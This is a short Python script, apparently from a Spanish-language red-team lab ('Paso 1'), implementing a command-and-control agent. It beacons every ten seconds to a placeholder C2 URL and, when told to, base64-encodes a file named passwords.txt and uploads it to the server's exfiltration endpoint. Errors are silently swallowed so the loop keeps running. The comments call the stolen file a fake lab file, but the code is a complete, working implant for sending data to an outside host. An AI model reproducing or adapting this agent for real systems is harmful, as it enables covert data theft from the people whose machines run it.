#!/usr/bin/env python3
"""agente.py — beacon + exfiltración por el canal directo (Paso 1)

El agente beaconea cada 10s. Cuando el C2 responde {"exfil": true},
"roba" passwords.txt y lo sube al panel. Solo stdlib.
"""
import json
import time
import socket
import getpass
import base64
import os
import urllib.request

C2 = "https://TU-C2.run.app"          # ← la URL de tu teamserver
ID = f"{getpass.getuser()}@{socket.gethostname()}"
OBJETIVO = "passwords.txt"            # el archivo "robado" (falso, del lab)


def post(ruta, datos):
    req = urllib.request.Request(C2 + ruta, data=json.dumps(datos).encode(),
                                 headers={"Content-Type": "application/json"})
    return json.loads(urllib.request.urlopen(req).read())


exfil_hecho = False
print(f"[*] agente {ID} — beaconeando a {C2}")
while True:
    try:
        resp = post("/beacon", {"id": ID})
        if resp.get("exfil") and not exfil_hecho and os.path.exists(OBJETIVO):
            datos = base64.b64encode(open(OBJETIVO, "rb").read()).decode()
            post("/exfil", {"id": ID, "archivo": OBJETIVO, "datos": datos})
            exfil_hecho = True
            print(f"[+] {OBJETIVO} entregado al C2 ({len(datos)} chars base64)")
    except Exception:
        pass  # reintenta en el siguiente ciclo
    time.sleep(10)
